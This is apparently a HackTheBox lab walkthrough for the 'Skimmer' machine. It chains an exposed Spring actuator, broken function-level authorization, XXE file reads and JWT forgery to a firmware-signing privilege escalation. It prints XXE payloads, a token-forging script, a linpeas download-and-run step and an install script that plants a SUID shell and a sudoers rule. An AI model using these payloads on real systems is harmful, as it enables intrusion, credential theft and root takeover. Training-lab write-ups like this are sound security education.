---
title: HackTheBox - OpGiltDoctrine-Skimmer
description: Walkthrough of the HackTheBox Medium machine OpGiltDoctrine-Skimmer - a Spring Boot Terminal Management System leaks its route table through an open actuator endpoint, a terminal-role JWT reaches the admin endpoints (BFLA), an XXE in the XML estate import reads application.yml for the DB and JWT secret, operator creds from PostgreSQL unlock SSH, and root falls to a signed-firmware deployment channel abused with the operator's SoftHSM signing token.
date: 2026-12-22
slug: HackTheBox-OpGiltDoctrine-Skimmer
teaser: /assets/images/htb-opgiltdoctrine-skimmer/teaser.png
categories:
- hackthebox
tags:
- hackthebox
- linux
- medium
- spring-boot
- actuator
- jwt
- bfla
- xxe
- info-leak
- postgresql
- credential-reuse
- softhsm
- pkcs11
- code-signing
- privilege-escalation
htb:
  machine: OpGiltDoctrine-Skimmer
  os: Linux
  difficulty: Medium
  icon: /assets/images/htb-opgiltdoctrine-skimmer/icon.png
---
Skimmer is a Medium Linux box themed around a bank's Terminal Management System - the Spring Boot service that ships firmware and config to payment terminals. The app leaks its full route table through an open Spring Boot actuator endpoint, a payment kiosk's credentials get us a terminal-role JWT, and the admin endpoints turn out to accept that low-privilege token (broken function-level authorization). One of those admin endpoints parses XML and is vulnerable to XXE, which reads `application.yml` and hands over the database credentials and the JWT signing secret. Postgres is exposed on the network, so we pull the operator's password hash out of it, crack it, and reuse it over SSH for the user flag. For root, a staging agent running as root installs firmware packages that have to be signed with an RSA key kept in a SoftHSM token - and the operator account can use that token, so we sign our own package and let the root agent run it.

# Nmap

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ nmap -sC -sV -oN skimmer.nmap 10.129.248.86
Nmap scan report for 10.129.248.86
Host is up (0.18s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
5432/tcp open  postgresql PostgreSQL DB 9.6.0 or later
8443/tcp open  http       Apache Tomcat (language: en)
|_http-title: Site doesn't have a title (application/json).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

SSH, a PostgreSQL server exposed straight to the network on 5432, and something HTTP on 8443. nmap guesses Tomcat, but 8443 is plain HTTP (not TLS) and answers JSON everywhere, so it's a Spring Boot REST API. An exposed database port this early usually means we'll find DB creds somewhere and be expected to connect to it directly.

# Enumerating the API on 8443

nmap only told us 8443 speaks HTTP. Browsing to it returns a Spring Boot Whitelabel error page with status 403 - the app is up, but everything is behind Spring Security:

![](/assets/images/htb-opgiltdoctrine-skimmer/02_forbidden_403.png)

A service that answers 403 everywhere with a Spring Boot error page is, well, Spring Boot. The usual first move there is to look for exposed actuator endpoints, so I fuzzed with the Spring Boot wordlist and two came back open:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ ffuf -u http://10.129.248.86:8443/FUZZ -w /usr/share/seclists/Discovery/Web-Content/Programming-Language-Specific/Java-Spring-Boot.txt -fc 403

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/
       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.248.86:8443/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/Programming-Language-Specific/Java-Spring-Boot.txt
 :: Filter           : Response status: 403
________________________________________________

actuator/health         [Status: 200, Size: 15, Words: 1, Lines: 1, Duration: 183ms]
actuator/mappings       [Status: 200, Size: 11013, Words: 79, Lines: 1, Duration: 183ms]
:: Progress: [202/202] :: Job [1/1] :: 55 req/sec :: Duration: [0:00:03] :: Errors: 0 ::
```

`health` just reports status:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s http://10.129.248.86:8443/actuator/health
{"status":"UP"}
```

`mappings` is the useful one - it dumps the entire Spring MVC route table, every controller and the URL it is bound to. Opened in Firefox the JSON viewer makes it easy to read:

![](/assets/images/htb-opgiltdoctrine-skimmer/01_actuator_mappings.png)

Pulling out the application handlers (ignoring the framework/actuator ones) gives the whole API:

```text
POST /api/v1/auth
GET  /api/v1/terminals
GET  /api/v1/terminals/{tid}/config
GET  /api/v1/terminals/{tid}/pending-update
GET  /api/v1/terminals/{tid}/pending-update-sig/{depId}
POST /api/v1/terminals/{tid}/update-status
GET  /api/v1/admin/estate
POST /api/v1/admin/estate/import        (consumes application/xml)
GET  /api/v1/admin/deployments/{id}
POST /api/v1/admin/deployments          (multipart: file, sig)
```

Two things stand out: a login endpoint, and an admin XML import that consumes `application/xml` - a candidate for XXE.

For completeness, fuzzing the root with `common.txt` only turns up `/logout`, and the SecLists `api/` wordlists against `/api/v1/` and `/api/v1/admin/` return nothing new, so the route table is the whole attack surface:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ ffuf -u http://10.129.248.86:8443/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -fc 403
________________________________________________

logout                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 180ms]
:: Progress: [4751/4751] :: Job [1/1] :: 84 req/sec :: Duration: [0:01:04] :: Errors: 0 ::
```

# Foothold - terminal token and BFLA

Now that the route table has given us real endpoints, trying one without a token confirms they're all locked - for example `/api/v1/terminals`:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -i http://10.129.248.86:8443/api/v1/terminals
HTTP/1.1 403
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
Content-Type: text/html;charset=UTF-8
```

HTB hands us a starting credential on the machine page - framed as loot recovered from the compromised payment kiosks:

> The loot collected from the compromised payment kiosks included the following terminal credentials.
>
> ```json
> {"terminalId":"WBK-0042","password":"WBK0042!prov"}
> ```

`POST /api/v1/auth` trades that terminal login for a JWT:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -X POST http://10.129.248.86:8443/api/v1/auth -H 'Content-Type: application/json' -d '{"terminalId":"WBK-0042","password":"WBK0042!prov"}'
{"role":"terminal","sub":"WBK-0042","token":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJXQkstMDA0MiIsInJvbGUiOiJ0ZXJtaW5hbCIsImlzcyI6Indiay10bXMiLCJpYXQiOjE3OTc5MjQ1MTIsImV4cCI6MTc5Nzk1MzMxMn0.gRqy1kCWSgrHJ3qoYdvWcfc9r-d-9tP0ut_BcuS_r2I","expiresIn":28800}
```

The role is `terminal`. Decoding the payload shows a plain low-privilege token:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ echo eyJzdWIiOiJXQkstMDA0MiIsInJvbGUiOiJ0ZXJtaW5hbCIsImlzcyI6Indiay10bXMiLCJpYXQiOjE3OTc5MjQ1MTIsImV4cCI6MTc5Nzk1MzMxMn0 | base64 -d
{"sub":"WBK-0042","role":"terminal","iss":"wbk-tms","iat":1797924512,"exp":1797953312}
```

Trying to inject `"role":"admin"` into the login body is ignored, so that is not the way in. I saved the token to a variable to keep the next commands readable:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ TOKEN=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJXQkstMDA0MiIsInJvbGUiOiJ0ZXJtaW5hbCIsImlzcyI6Indiay10bXMiLCJpYXQiOjE3OTc5MjQ1MTIsImV4cCI6MTc5Nzk1MzMxMn0.gRqy1kCWSgrHJ3qoYdvWcfc9r-d-9tP0ut_BcuS_r2I
```

The `terminal` token reads the estate just fine:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -H "Authorization: Bearer $TOKEN" http://10.129.248.86:8443/api/v1/admin/estate | head -c 200
{"merchant":"Wrenford Bank Retail","terminals":[{"tid":"WBK-0041","mid":"MID700042","model":"VerifoneP400"
```

That is an `/admin/` endpoint answering a terminal token. Poking the other admin routes, they all respond with `400` (bad request) rather than `403` (forbidden), which means the token is authorized for them - they only reject the body:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/xml' --data '<estate></estate>' http://10.129.248.86:8443/api/v1/admin/estate/import
{"message":"No <terminal> elements found in document; expected: <terminals><terminal><name/><tid/><mid/></terminal></terminals>","error":"Bad Request"}
```

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -X POST -H "Authorization: Bearer $TOKEN" http://10.129.248.86:8443/api/v1/admin/deployments
{"missing":["file","sig"],"error":"Required multipart field(s) missing"}
```

So the admin functions are gated by "are you logged in" instead of "are you an admin" - broken function-level authorization. The error even tells us the exact XML schema the import wants.

# Arbitrary file read - XXE in the estate import

A valid import echoes each terminal's `name` back in the response:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/xml' --data '<terminals><terminal><name>test-kiosk</name><tid>WBK-9999</tid><mid>MID700042</mid></terminal></terminals>' http://10.129.248.86:8443/api/v1/admin/estate/import
{"imported":0,"count":1,"terminals":[{"valid":false,"tid":"WBK-9999","mid":"MID700042","name":"test-kiosk"}],"status":"rejected"}
```

Since `name` comes straight back, an external entity in that field is reflected - in-band XXE. The payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE terminals [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<terminals><terminal><name>&xxe;</name><tid>WBK-9999</tid><mid>MID700042</mid></terminal></terminals>
```

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/xml' --data @passwd.xml http://10.129.248.86:8443/api/v1/admin/estate/import
{"imported":0,"count":1,"terminals":[{"valid":false,"tid":"WBK-9999","mid":"MID700042","name":"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n...\ntms:x:1100:999::/opt/wbk-tms:/usr/sbin/nologin\n"}],"status":"rejected"}
```

File read works, and the last line gives us the service account and its home, `tms` with home `/opt/wbk-tms`. The `\n`-joined output in a single JSON field is annoying to read, so I dropped it into a small wrapper that swaps the file path in and splits the result back into lines:

```bash
#!/bin/bash
# xxe.sh <file-url>  - read a file through the estate-import XXE
# needs $TOKEN set to a valid JWT; file contents come back in terminals[0].name
P="$1"
read -r -d '' XML <<EOF
<?xml version="1.0"?>
<!DOCTYPE terminals [ <!ENTITY xxe SYSTEM "$P"> ]>
<terminals><terminal><name>&xxe;</name><tid>WBK-9999</tid><mid>MID700042</mid></terminal></terminals>
EOF
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/xml' \
     --data "$XML" http://10.129.248.86:8443/api/v1/admin/estate/import \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["terminals"][0]["name"])'
```

A missing file comes back as `No such file or directory`, so it doubles as a way to check paths exist. The target is the Spring config. Reading `/opt/wbk-tms/application.yml`:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ ./xxe.sh file:///opt/wbk-tms/application.yml
spring:
  datasource:
    url: jdbc:postgresql://db:5432/tmsdb
    username: tmsapp
    password: "Wrenf0rd$ecure2024!"
  sql:
    init:
      mode: never

server:
  port: 8443

wbk:
  jwt:
    secret: wbk-tms-jwt-secret-dev-2024-ring
  spool:
    path: /var/spool/wbk-tms/deployments
  output:
    path: /var/spool/wbk-tms/output

management:
  endpoints:
    web:
      exposure:
        include: health,mappings
```

That gives up the PostgreSQL credentials (`tmsapp` / `Wrenf0rd$ecure2024!`) and the HS256 JWT secret (`wbk-tms-jwt-secret-dev-2024-ring`).

## Forging an admin token

With the secret I can sign a token for any role. The deployment upload later wants an admin token, so I built one with a short script that HMACs the standard wbk-tms claims:

```python
#!/usr/bin/env python3
# forge_jwt.py <secret> <sub> <role>
import base64, hashlib, hmac, json, sys, time
secret, sub, role = sys.argv[1], sys.argv[2], sys.argv[3]
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
hdr = b64(b'{"alg":"HS256"}')
now = int(time.time())
pl  = b64(json.dumps({"sub":sub,"role":role,"iss":"wbk-tms","iat":now,"exp":now+28800},
                     separators=(",",":")).encode())
sig = b64(hmac.new(secret.encode(), f"{hdr}.{pl}".encode(), hashlib.sha256).digest())
print(f"{hdr}.{pl}.{sig}")
```

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ python3 forge_jwt.py wbk-tms-jwt-secret-dev-2024-ring admin admin
eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiIsImlzcyI6Indiay10bXMiLCJpYXQiOjE3OTc5MjQ2MDEsImV4cCI6MTc5Nzk1MzQwMX0.6l6X7v...
```

A token signed with a wrong secret gets a 403; this one is accepted as admin. (BFLA already reached the admin endpoints with the terminal token, so this is really just a clean admin identity to use for the upload.)

# PostgreSQL - operator credentials

Postgres is open on 5432 and the leaked creds log straight in. Listing the tables:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ psql -h 10.129.248.86 -U tmsapp -d tmsdb
Password for user tmsapp:
psql (16.3 (Debian), server 16.3)
tmsdb=> \dt
              List of relations
 Schema |       Name       | Type  |  Owner
--------+------------------+-------+----------
 public | deployments      | table | postgres
 public | merchants        | table | postgres
 public | operators        | table | postgres
 public | service_accounts | table | postgres
 public | terminals        | table | postgres
(5 rows)
```

The `operators` table has an SSH username and an MD5 hash:

```console
tmsdb=> select * from operators;
 id | username |          password_hash           | ssh_user
----+----------+----------------------------------+----------
  1 | operator | 7c6a180b36896a0a8c02787eeafb0e4c | operator
(1 row)
```

`7c6a180b36896a0a8c02787eeafb0e4c` is a well-known MD5 - `password1`:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ echo 7c6a180b36896a0a8c02787eeafb0e4c > hash.txt
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
password1        (?)
1g 0:00:00:00 DONE
```

The `service_accounts` table holds a second MD5 that cracks to `bigmoney1`, but that account (`fiserv_posconnect`) is for a payment-gateway MAC key and turns out to be a decoy.

# Shell as operator

`operator` / `password1` is reused on SSH:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ ssh operator@10.129.248.86
operator@10.129.248.86's password:
Linux tms01 6.1.0-23-amd64 #1 SMP Debian 6.1.99-1 x86_64

operator@tms01:~$ id
uid=1001(operator) gid=100(users) groups=100(users),37(operator),993(softhsm)
operator@tms01:~$ cat user.txt
****************************
```

The group list has `softhsm` in it, which turns out to be the way to root.

# Privilege escalation - signing a firmware deployment

## Enumeration

I pulled LinPEAS over from the attack box and ran it:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ python3 -m http.server 8000
```

```console
operator@tms01:~$ wget -q http://10.10.14.2:8000/linpeas.sh
operator@tms01:~$ chmod +x linpeas.sh
operator@tms01:~$ ./linpeas.sh | tee /tmp/linpeas.txt
```

The parts that matter: a root process polling for firmware, a systemd unit flagged as interesting, and a set of SoftHSM files that are root-owned but readable by the `softhsm` group we're in:

```text
╔══════════╣ Processes, Cron, Services, Timers & Sockets
root        1126  /usr/bin/python3 /opt/wbk-tms/staging-agent/agent.py
1100        1340  java -jar /opt/wbk-tms/tms-web.jar --spring.config.location=file:/opt/wbk-tms/application.yml

╔══════════╣ Analyzing SystemD Files
wbk-staging-agent.service     loaded active running WBK Staging Terminal Agent
  Potential issue in service: wbk-staging-agent.service

╔══════════╣ Readable files belonging to root and readable by me but not world readable
-rw-r----- 1 root softhsm 394 /etc/softhsm/softhsm2.conf
-rw-r----- 1 root softhsm 320 /var/lib/softhsm/tokens/.../token.object
```

So a **root** agent (`agent.py`, unit `wbk-staging-agent.service`) handles firmware, and the `softhsm` token store is group-readable by us. The deployment format is documented in `/opt/wbk-tms/README.md`, which is world-readable:

```console
operator@tms01:~$ cat /opt/wbk-tms/README.md
# Firmware Deployments
...
- `manifest.json` - Specifies the application, firmware version, and installation script.
- `scripts/install.sh` - Script executed during installation.
...
The `install` field specifies the script that the deployment system runs when applying the update.
...
## Package Signing
Firmware packages must be signed using a signing key stored in Wrenford Bank's HSM before
deployment. The deployment system rejects unsigned packages or packages with invalid signatures.
```

A package is a `.tar.gz` with a `manifest.json` whose `install` field names a script the root agent runs. Packages must be signed, and the verification public key is in `/opt/wbk-tms/keys/staging-pub.pem`. The signing side is where it breaks - the HSM config under `/opt/wbk-tms/config/` is world-readable and contains the token PIN in cleartext:

```console
operator@tms01:~$ cat /opt/wbk-tms/config/staging-hsm.conf
# WBK Staging Ring HSM signing configuration
[wbk-signing]
module    = /usr/lib/softhsm/libsofthsm2.so
token     = WBK-Staging-Signing
pin       = 4wbk!Sign24
key-label = WBK-staging-sign
key-id    = 01
```

It is a SoftHSM2 token, and because `operator` is in the `softhsm` group it can use the token store. Logging in with that PIN shows the RSA signing key:

```console
operator@tms01:~$ pkcs11-tool --module /usr/lib/softhsm/libsofthsm2.so --token-label WBK-Staging-Signing --login --pin '4wbk!Sign24' --list-objects
Public Key Object; RSA 2048 bits
  label:      WBK-staging-sign
  ID:         01
Private Key Object; RSA
  label:      WBK-staging-sign
  ID:         01
  Usage:      decrypt, sign, unwrap
  Access:     sensitive, always sensitive, never extractable, local
```

The private key is `never extractable`, so we can't pull it out - but we don't need to. The token will sign data for us in place, which is all the deployment check cares about. Plan: build a package whose install script gives us root, sign it on the HSM, and submit it through the deployment API for the root agent to run.

## Building and signing the package

The install script just drops a SUID bash and a sudoers rule:

```bash
#!/bin/sh
# scripts/install.sh
set -e
echo "Installing terminal firmware..."
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
echo "operator ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/operator
chmod 440 /etc/sudoers.d/operator
echo "done"
```

Build the tree per the README (manifest.json pointing `install` at `scripts/install.sh`, matching `checksums.sha256`), tar it up, and copy it to the box:

```console
┌──(kali㉿kali)-[~/htb/skimmer/fw]
└─$ cat manifest.json
{
  "app": "wbk-terminal-fw",
  "version": "9.9.9",
  "install": "scripts/install.sh"
}

┌──(kali㉿kali)-[~/htb/skimmer/fw]
└─$ find . -type f ! -name checksums.sha256 | sort | xargs sha256sum > checksums.sha256
┌──(kali㉿kali)-[~/htb/skimmer/fw]
└─$ tar czf ../update.tar.gz .
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ scp update.tar.gz operator@10.129.248.86:/tmp/
operator@10.129.248.86's password:
update.tar.gz                              100%  981    12.8KB/s   00:00
```

Sign it on the box with the staging token, then confirm it verifies against the deployment system's public key:

```console
operator@tms01:/tmp$ pkcs11-tool --module /usr/lib/softhsm/libsofthsm2.so --token-label WBK-Staging-Signing --login --pin '4wbk!Sign24' --sign --mechanism SHA256-RSA-PKCS --input-file update.tar.gz --output-file update.tar.gz.sig
Using signature algorithm SHA256-RSA-PKCS

operator@tms01:/tmp$ openssl dgst -sha256 -verify /opt/wbk-tms/keys/staging-pub.pem -signature update.tar.gz.sig update.tar.gz
Verified OK
```

## Submitting the deployment

Copy the signature back and submit the package + signature to the deployment endpoint with the admin token:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ scp operator@10.129.248.86:/tmp/update.tar.gz.sig .
operator@10.129.248.86's password:

┌──(kali㉿kali)-[~/htb/skimmer]
└─$ ADMIN=$(python3 forge_jwt.py wbk-tms-jwt-secret-dev-2024-ring admin admin)
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -X POST -H "Authorization: Bearer $ADMIN" -F 'file=@update.tar.gz' -F 'sig=@update.tar.gz.sig' http://10.129.248.86:8443/api/v1/admin/deployments
{"ring":"staging","msg":"Package queued for deployment","status":"queued","id":"f94c287b-b15c-4409-b917-43f04d2f60c3"}
```

A few seconds later the deployment status flips to `installed`:

```console
┌──(kali㉿kali)-[~/htb/skimmer]
└─$ curl -s -H "Authorization: Bearer $ADMIN" http://10.129.248.86:8443/api/v1/admin/deployments/f94c287b-b15c-4409-b917-43f04d2f60c3
{"id":"f94c287b-b15c-4409-b917-43f04d2f60c3","ring":"staging","status":"installed","target_tid":"WBK-staging","created_at":"2026-12-22T07:42:29.401+00:00","updated_at":"2026-12-22T07:42:36.524+00:00"}
```

Back in the SSH session the SUID bash and sudoers rule are there, and we're root:

```console
operator@tms01:~$ ls -l /tmp/rootbash
-rwsr-xr-x 1 root root 1265648 Dec 22 07:42 /tmp/rootbash
operator@tms01:~$ sudo -l
User operator may run the following commands on tms01:
    (ALL) NOPASSWD: ALL
operator@tms01:~$ sudo cat /root/root.txt
********************************
```

# Recap

- `/actuator/mappings` is exposed unauthenticated and leaks the whole route table.
- Kiosk creds give a terminal-role JWT, and BFLA lets that token reach the `/api/v1/admin/*` endpoints.
- The admin XML estate-import is vulnerable to XXE; reading `application.yml` gives the Postgres creds and the JWT secret.
- Postgres is exposed on 5432; the `operators` table gives `operator` / `password1`, reused over SSH for the user flag.
- A root staging agent installs signed firmware packages; the signing-token PIN is world-readable and `operator` is in the `softhsm` group, so we sign our own package and let the root agent run its install script.
